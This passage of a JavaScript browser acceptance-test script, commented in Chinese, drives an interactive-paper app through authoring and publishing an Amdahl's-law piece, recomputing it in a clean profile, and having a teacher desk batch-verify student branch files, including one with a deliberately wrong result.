      predicate: 's == 0 or S <= 1/s', author: '丁（对 Amdahl 论证的公式化转述）', scope: '本作品的整个可调域；原论文是定性论证，没有写出这个式子。', sourceIndex: 0, locator: '全文论证，第 483–485 页', quote: '',
    },
  ],
  baselineExpected: { S: '8' },
  checkpoints: [
    { label: '四个核、四分之一串行', inputs: { s: '0.25', p: '4' }, expected: { S: '16/7' } },
    { label: '八个核、四分之一串行', inputs: { s: '0.25', p: '8' }, expected: { S: '32/11' } },
  ],
  challenge: '把串行比例从 0 改到 0.25，再把处理器从 4 加到 8，会发生什么？',
  guessPrompt: '先猜一猜：一个完全可并行的程序用上 8 个核，会快几倍？',
  guesses: [['正好 8 倍', 'S == 8'], ['不到 8 倍', 'S < 8'], ['超过 8 倍', 'S > 8']],
  derivation: '设单处理器耗时为 1。串行部分耗时 s；并行部分 1 − s 被 p 个处理器均分后耗时 (1 − s)/p。总耗时 s + (1 − s)/p，所以加速比 S = 1 / (s + (1 − s)/p)。p 越大，S 越接近 1/s，但到不了。',
  license: 'Amdahl 1967 年论文与 LLNL 教程的版权归各自权利人，本作品只携带定位与一句短摘。原始研究（定性论证）与这里采用的理想化公式分开标注。作品自身内容允许署名改编。',
};

async function roleDing() {
  const R = '丁';
  const { ctx, page } = await openProfile('ding');
  await expectBlank(R, page);
  await setName(page, '丁');
  await page.click('[data-testid="new-blank"]');
  const F = (p) => `[data-field="${p}"]`;
  await page.waitForSelector(F('title'));
  const fill = (p, v) => page.fill(F(p), v);
  const fillName = async (p, v) => { await page.fill(F(p), v); await page.locator(F(p)).dispatchEvent('change'); };
  const add = async (key, firstField) => { await page.click(`[data-add="${key}"]`); await page.waitForSelector(F(firstField)); };

  await fill('title', AMDAHL.title);
  await fill('question', AMDAHL.question);
  await fill('intro', AMDAHL.intro);
  eq(R, '创作器：空白草稿默认是通用视图（没有专用路由或视图）', 'generic', await page.inputValue(F('view')));

  for (const [i, s] of AMDAHL.sources.entries()) {
    await add('sources', `sources.${i}.title`);
    await page.selectOption(F(`sources.${i}.kind`), s.kind);
    for (const k of ['year', 'title', 'authors', 'url', 'locator', 'excerpt', 'excerptNote']) await fill(`sources.${i}.${k}`, s[k]);
  }
  for (const [i, a] of AMDAHL.assumptions.entries()) {
    await add('assumptions', `assumptions.${i}.text`);
    await fill(`assumptions.${i}.text`, a);
  }
  for (const [i, p] of AMDAHL.parameters.entries()) {
    await add('parameters', `parameters.${i}.name`);
    await fillName(`parameters.${i}.name`, p.name);
    await page.waitForSelector(F(`parameters.${i}.label`));
    await page.selectOption(F(`parameters.${i}.kind`), p.kind);
    for (const k of ['label', 'unit', 'min', 'max', 'step', 'baseline', 'note']) await fill(`parameters.${i}.${k}`, p[k]);
  }
  await add('outputs', 'outputs.0.name');
  await fillName('outputs.0.name', AMDAHL.output.name);
  await page.waitForSelector(F('outputs.0.expr'));
  for (const k of ['label', 'unit', 'note']) await fill(`outputs.0.${k}`, AMDAHL.output[k]);
  for (const id of ['A1', 'A2', 'A3']) await page.check(`[data-check="outputs.0.assumptionIds:${id}"]`);

  // 公式错误要在对应字段提示
  await fill('outputs.0.expr', '1 / (s + (1 - s)/q)');
  await page.waitForFunction(() => document.querySelector('[data-error-for="outputs.0.expr"]')?.textContent.includes('尚未定义'));
  has(R, '创作器：公式引用未定义变量时，在公式字段下提示', '用到了尚未定义的变量“q”', await text(page, '[data-error-for="outputs.0.expr"]'));
  await fill('outputs.0.expr', 'while(true){}');
  await page.waitForFunction(() => document.querySelector('[data-error-for="outputs.0.expr"]')?.textContent.includes('不认识的字符'));
  has(R, '创作器：公式里写循环或代码时被拒绝', '不认识的字符', await text(page, '[data-error-for="outputs.0.expr"]'));
  await fill('outputs.0.expr', AMDAHL.output.expr);

  for (const [i, c] of AMDAHL.claims.entries()) {
    await add('claims', `claims.${i}.text`);
    await page.selectOption(F(`claims.${i}.quantifier`), c.quantifier);
    await page.waitForSelector(F(`claims.${i}.text`));
    await page.selectOption(F(`claims.${i}.provenance`), c.provenance);
    await page.selectOption(F(`claims.${i}.sourceId`), `S${c.sourceIndex + 1}`);
    for (const k of ['text', 'predicate', 'author', 'scope', 'locator', 'quote']) await fill(`claims.${i}.${k}`, c[k]);
    if (c.at) {
      for (const [n, v] of Object.entries(c.at)) await fill(`claims.${i}.at.${n}`, v);
      for (const [n, v] of Object.entries(c.expected)) await fill(`claims.${i}.expectedText.${n}`, v);
    }
  }
  await fill('baseline.expectedText.S', AMDAHL.baselineExpected.S);
  await fill('tolerance.abs', '1e-9');
  eq(R, '创作器：证据类型只有“模型推导／确定性计算”可选（不能标为硬件测量）', '模型推导／确定性计算', (await page.$$eval(`${F('baseline.evidenceType')} option`, (os) => os.map((o) => o.textContent))).join('|'));
  for (const [i, k] of AMDAHL.checkpoints.entries()) {
    await add('checkpoints', `checkpoints.${i}.label`);
    await fill(`checkpoints.${i}.label`, k.label);
    for (const [n, v] of Object.entries(k.inputs)) await fill(`checkpoints.${i}.inputs.${n}`, v);
    for (const [n, v] of Object.entries(k.expected)) await fill(`checkpoints.${i}.expectedText.${n}`, v);
  }
  await fill('challenge.prompt', AMDAHL.challenge);
  await fill('challenge.guessPrompt', AMDAHL.guessPrompt);
  for (const [i, [label, when]] of AMDAHL.guesses.entries()) {
    await add('guessOptions', `challenge.guessOptions.${i}.label`);
    await fill(`challenge.guessOptions.${i}.label`, label);
    await fill(`challenge.guessOptions.${i}.when`, when);
  }
  await fill('derivation', AMDAHL.derivation);
  await fill('license', AMDAHL.license);

  await page.waitForSelector('[data-testid="no-errors"]');
  has(R, '创作器：预览显示读者实际看到的开场问题', AMDAHL.question, await text(page, '[data-testid="preview"]'));
  has(R, '创作器：预览显示猜测选项', '不到 8 倍', await text(page, '[data-testid="preview"]'));
  await page.click('[data-testid="run-baseline"]');
  await page.waitForSelector('[data-testid="baseline-check"]');
  eq(R, '创作器：基线与两个检查点在本机跑通', 'consistent', await page.getAttribute('[data-testid="baseline-check"]', 'data-status'));
  await shot(page, '11-丁-创作器-运行基线');
  await fill('meta.contribution', '从空白录入 Amdahl 理想化公式：两条来源分开标注，三条假设，三个验收点，发行第一代。');
  await page.click('[data-testid="publish-version"]');
  await page.waitForSelector('[data-testid="version-id"]');
  ids.amdahl = await versionId(page);
  record(R, '发行：得到稳定版本标识', 'lpv-＋16 位十六进制', ids.amdahl, /^lpv-[0-9a-f]{16}$/.test(ids.amdahl));
  eq(R, '读者页用的是通用路由 #/v/<版本>', `#/v/${ids.amdahl}`, await page.evaluate(() => location.hash));

  await page.click('[data-testid="guess-0"]');
  await page.waitForSelector('[data-testid="guess-feedback"]');
  eq(R, 's=0, p=8：S', '8', await outRaw(page, 'S'));
  has(R, '结果表带单位', '倍', await text(page, '[data-testid="results-table"]'));
  await recompute(page, { s: '0.25', p: '4' }, 'p = 4');
  const s1 = Number(await outRaw(page, 'S'));
  record(R, 's=0.25, p=4：S 与 16/7 的差 ≤ 1e-9', `${16 / 7}`, `${s1}（差 ${Math.abs(s1 - 16 / 7)}）`, Math.abs(s1 - 16 / 7) <= 1e-9);
  await recompute(page, { s: '0.25', p: '8' }, 'p = 8');
  const s2 = Number(await outRaw(page, 'S'));
  record(R, 's=0.25, p=8：S 与 32/11 的差 ≤ 1e-9', `${32 / 11}`, `${s2}（差 ${Math.abs(s2 - 32 / 11)}）`, Math.abs(s2 - 32 / 11) <= 1e-9);
  await waitVerdict(page, 'C2', 'p = 8');
  eq(R, '判定 C2（全称）：此处成立但不构成证明', 'holds-here', await verdictCode(page, 'C2'));
  eq(R, '判定 C1（此例 s=0,p=8）：条件已改，未检验原句', 'changed', await verdictCode(page, 'C1'));
  await page.fill('[data-testid="input-p"]', '3.5');
  await page.click('[data-testid="recompute"]');
  await page.waitForSelector('[data-testid="domain-error"]');
  has(R, '处理器数填 3.5：按整数约束拒绝', 'p = 3.5 不是整数', await text(page, '[data-testid="domain-error"]'));
  await shot(page, '12-丁-Amdahl-读者视图');
  files.D = await exportHere(page, '丁');
  await ctx.close();

  // 干净环境复算
  const R2 = '己（干净环境复算 Amdahl）';
  const c2 = await openProfile('ji');
  await expectBlank(R2, c2.page);
  await setName(c2.page, '己');
  const imp = await importFile(c2.page, files.D);
  eq(R2, '导入丁的文件：通过内容校验', 'ok', imp.status);
  await openImported(c2.page);
  eq(R2, '打开的是丁发行的版本', ids.amdahl, await versionId(c2.page));
  const v = await verifyHere(c2.page);
  eq(R2, '独立重跑：整体状态', 'consistent', v.status);
  const lines = [['baseline', 's = 0，p = 8', 8], ['K1', 's = 0.25，p = 4', 16 / 7], ['K2', 's = 0.25，p = 8', 32 / 11]];
  ids.amdahlChecks = [];
  for (const [id, cond, exact] of lines) {
    const r = row(v, id, 'S');
    const diff = Math.abs(Number(r.mine) - exact);
    ids.amdahlChecks.push({ target: id, inputs: cond, recorded: r.rec, recomputed: r.mine, tolerance: r.tol, pass: r.pass });
    record(R2, `复算 ${id}（${cond}）：原值 ${r.rec}，容差 ${r.tol}`, `|本机算得 − ${exact}| ≤ 1e-9 且判为一致`, `本机算得 ${r.mine}，差 ${diff}，判定 ${r.pass === 'true' ? '一致' : '不一致'}`, diff <= 1e-9 && r.pass === 'true');
  }
  await c2.page.click('[data-testid="guess-skip"]');
  await c2.page.waitForSelector('[data-testid="credits"]');
  const cr = await text(c2.page, '[data-testid="credits"]');
  has(R2, '署名表：原始研究的作者', '原论文作者 Gene M. Amdahl', cr);
  has(R2, '署名表：教程公式的出处单独标注', '教材／教程作者 Lawrence Livermore National Laboratory', cr);
  has(R2, '署名表：作品作者丁', '作品作者 丁（自填）', cr);
  await c2.page.waitForSelector('[data-testid="source-S1"]');
  has(R2, '来源 S1 未携带原句时明说', '没有随作品携带原句', await text(c2.page, '[data-testid="source-S1"]'));
  await shot(c2.page, '13-己-Amdahl-干净环境复算');
  await c2.ctx.close();
}

// ============================================================================
// 教师复核台：整班分支，同一版本，批量复验
// ============================================================================
async function simulatedStudent(v1, { name, N, statement, tamper }) {
  const spec = v1.body.spec;
  const res = execute(spec, { N });
  const at = new Date().toISOString();
  const run = await makeRun({ versionId: v1.id, result: res, name, purpose: 'explore', now: at });
  const outputs = { ...res.outputs };
  if (tamper) outputs['T新'] += 3;
  const finding = await makeFinding({ versionId: v1.id, claimId: 'C2', type: 'observation', statement, inputs: res.inputs, runId: run.id, observation: `在 N = ${N} 辆 下的观察。`, judgments: [], explanation: null, name, now: at });
  const built = branchSpec(spec, { inputs: res.inputs, outputs });
  const child = await makeChildVersion({
    parent: v1, spec: built.spec, name, role: 'brancher', contribution: `把总车流改为 ${N} 辆并发表发现。`, changeNote: statement,
    branch: { type: 'observation', statement, findingId: finding.id, claimId: 'C2', fromInputs: { N: 4000 }, toInputs: res.inputs }, now: at,
  });
  return JSON.stringify(await buildPackage({ headId: child.id, versions: [v1, child], runs: [run], findings: [finding], exportedBy: name, exportedAt: at }), null, 1);
}

async function roleTeacher() {
  const R = '教师（复核台）';
  const v1 = (await readPackage(await fs.readFile(files.A, 'utf8'))).head;
  const dir = path.join(OUT, '模拟学生文件');
  await fs.mkdir(dir, { recursive: true });
  const lin = path.join(dir, '学生小林.lpaper.json');
  await fs.writeFile(lin, await simulatedStudent(v1, { name: '小林', N: 3500, statement: '车流到 3500 时，加路还是更慢，只是差得少了。' }));
  const zhou = path.join(dir, '学生小周（结果记错）.lpaper.json');
  await fs.writeFile(zhou, await simulatedStudent(v1, { name: '小周', N: 2500, statement: '2500 辆时加路更快。', tamper: true }));

  const { ctx, page } = await openProfile('teacher');
  await expectBlank(R, page);
  await setName(page, '教师');
  await importFile(page, files.A);
  await go(page, `#/desk/${ids.v1}`, '[data-testid="desk-files"]');
  eq(R, '复核台：作业版本就是甲的第 1 代', ids.v1, await text(page, '[data-testid="desk-base-id"]'));
  await page.setInputFiles('[data-testid="desk-files"]', [files.B, lin, zhou, files.fixtures.damaged, files.D]);
  await page.waitForSelector('[data-testid="desk-table"] tbody tr:nth-child(3)');
  await page.waitForFunction(() => document.querySelectorAll('[data-testid="desk-table"] tbody tr[data-status="unverified"]').length === 0);
  const count = (k) => page.getAttribute(`[data-testid="desk-count-${k}"]`, 'data-count');
  eq(R, '一次收进 5 个文件：基于本版本的分支数', '3', await count('total'));
  eq(R, '复验一致的份数（乙、小林）', '2', await count('consistent'));
  eq(R, '复验不一致的份数（小周把结果记错）', '1', await count('bad'));
  eq(R, '本批文件内容校验失败（损坏的文件）', '1', await count('failed-files'));
  eq(R, '本批不基于这个版本（Amdahl 作品）', '1', await count('foreign'));
  const st = (name) => page.getAttribute(`[data-testid="desk-table"] tr[data-student="${name}"]`, 'data-status');
  eq(R, '乙：本机复验', 'consistent', await st('乙'));
  eq(R, '小林：本机复验', 'consistent', await st('小林'));
  eq(R, '小周：本机复验（不沿用学生文件里的成功标记）', 'mismatch', await st('小周'));
  has(R, '小周：复验结论', '基线复验不一致', await text(page, '[data-testid="desk-table"] tr[data-student="小周"]'));
  has(R, '乙：表里显示其改过的条件', '从 4000 改为 2000', await text(page, '[data-testid="desk-table"] tr[data-student="乙"]'));
  await shot(page, '14-教师复核台');
  const [download] = await Promise.all([page.waitForEvent('download'), page.click('[data-testid="desk-export-csv"]')]);
  const csvDir = path.join(OUT, '教师');
  await fs.mkdir(csvDir, { recursive: true });
  const csvPath = path.join(csvDir, download.suggestedFilename());
  await download.saveAs(csvPath);
  const csv = await fs.readFile(csvPath, 'utf8');
  record(R, '班级汇总 CSV：表头 + 3 行学生', '4 行', `${csv.trim().split(/\r?\n/).length} 行`, csv.trim().split(/\r?\n/).length === 4);
  has(R, '班级汇总 CSV：含小周的不一致结论', '基线复验不一致', csv);
  files.csv = csvPath;
  await ctx.close();
}

// ============================================================================
async function main() {
  const startedAt = new Date().toISOString();
  await fs.rm(OUT, { recursive: true, force: true });
  await fs.mkdir(SHOTS, { recursive: true });
  profilesDir = await fs.mkdtemp(path.join(os.tmpdir(), 'living-paper-e2e-'));

  const server = createServer();
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  BASE = `http://localhost:${server.address().port}`;

  let browserInfo = '';
  try {
    const probe = await chromium.launch({ channel: 'chrome', headless: true });
    browserInfo = `Google Chrome ${probe.version()}`;
    await probe.close();
  } catch {
    channel = 'msedge';
    const probe = await chromium.launch({ channel, headless: true });
    browserInfo = `Microsoft Edge ${probe.version()}`;
    await probe.close();
  }
  console.log(`浏览器：${browserInfo}（${HEADED ? '有界面' : '无界面'}模式）　地址：${BASE}`);

  let crashed = null;
  try {
    await roleJia();
    await roleYi();
    await roleBing();
    await roleWu();
    await roleInspector();
    await roleDing();
    await roleTeacher();
  } catch (e) {
    crashed = e;
    console.error('验收脚本中断：', e);
  }
  server.close();
  await fs.rm(profilesDir, { recursive: true, force: true }).catch(() => {});

  if (UPDATE_SAMPLES && !crashed && files.A && files.D) {
    const samples = path.join(ROOT, 'samples');
    await fs.rm(samples, { recursive: true, force: true });
    await fs.mkdir(samples, { recursive: true });
    const a = path.basename(files.A);
    const d = path.basename(files.D);
    await fs.copyFile(files.A, path.join(samples, a));
    await fs.copyFile(files.D, path.join(samples, d));
    await fs.writeFile(path.join(samples, 'index.json'), `${JSON.stringify([
      { file: a, title: '给城市加一条路，谁会更早到家？', question: '如果你能免费修这条路，大家会更快到家吗？', note: '交通实验 · Braess 悖论 · 第 1 代，署名甲。由浏览器验收中的“甲”经创作器发行并导出。' },
      { file: d, title: '给程序加八个核，能快八倍吗？', question: '给程序加八个核，它能快八倍吗？', note: '并行计算 · Amdahl 理想化公式 · 第 1 代，署名丁。由浏览器验收中的“丁”从空白表单录入并导出。' },
    ], null, 1)}\n`);
    console.log(`样作已更新：samples/${a}，samples/${d}`);
  }

  const failed = steps.filter((s) => !s.pass);
  const rel = (p) => (p ? path.relative(ROOT, p).replace(/\\/g, '/') : null);
  await fs.writeFile(path.join(ROOT, 'acceptance', 'e2e-results.json'), `${JSON.stringify({
    startedAt, finishedAt: new Date().toISOString(), browser: browserInfo, headless: !HEADED,
    isolation: '每个角色一个全新的 Chrome 用户配置目录（launchPersistentContext），互不共享存储',
    total: steps.length, passed: steps.length - failed.length, failed: failed.length,
    crashed: crashed ? String(crashed.stack ?? crashed) : null, pageErrors, ids,
    files: { A: rel(files.A), B: rel(files.B), C: rel(files.C), D: rel(files.D), csv: rel(files.csv), fixtures: Object.fromEntries(Object.entries(files.fixtures ?? {}).map(([k, v]) => [k, rel(v)])) },
    steps,
  }, null, 1)}\n`);
  console.log(`\n共 ${steps.length} 项检查：通过 ${steps.length - failed.length}，未通过 ${failed.length}；页面错误 ${pageErrors.length} 条。`);
  for (const f of failed) console.log(`  ✖ [${f.role}] ${f.step}`);
  for (const e of pageErrors) console.log(`  页面错误：${e}`);
  process.exit(crashed || failed.length || pageErrors.length ? 1 : 0);
}

main();
